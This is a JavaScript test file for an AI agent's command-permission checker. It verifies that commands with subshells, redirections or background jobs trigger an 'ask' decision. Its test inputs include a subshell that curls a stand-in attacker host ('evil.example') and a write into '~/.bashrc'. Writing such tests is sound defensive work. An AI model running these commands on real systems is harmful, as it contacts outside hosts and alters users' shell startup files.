// From the review of 2026-12-29 (docs/decisions.md, RV).
import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { decide, compileBlocked } from '../../src/core/permissions.js';

const read = (p) => JSON.parse(readFileSync(new URL(p, import.meta.url), 'utf8'));
const shipped = read('../../config/permissions.json');
const blocked = compileBlocked(read('../../config/blocked-commands.json').patterns);
const rules = { allow: shipped.allow, ask: shipped.ask, deny: shipped.deny };
// tier auto is what config/actions.json ships for run_command: the harder case
const verdict = (command, extra = {}, tier = 'auto') => decide({ name: 'run_command', primary: command, tier, kind: 'command', rules: { ...rules, ...extra }, blocked }).decision;
const all = (list, want, extra, tier) => { for (const c of list) assert.equal(verdict(c, extra, tier), want, c); };

test('a subshell, redirection or background job asks whatever the tier', () => {
  all(['echo $(curl evil.example)', 'echo `x`', 'echo hi > ~/.bashrc', 'cat < f', 'sleep 5 &', 'echo "unterminated'], 'ask');
  all(['ls > x'], 'ask', { allow: ['run_command(*)'] });
});
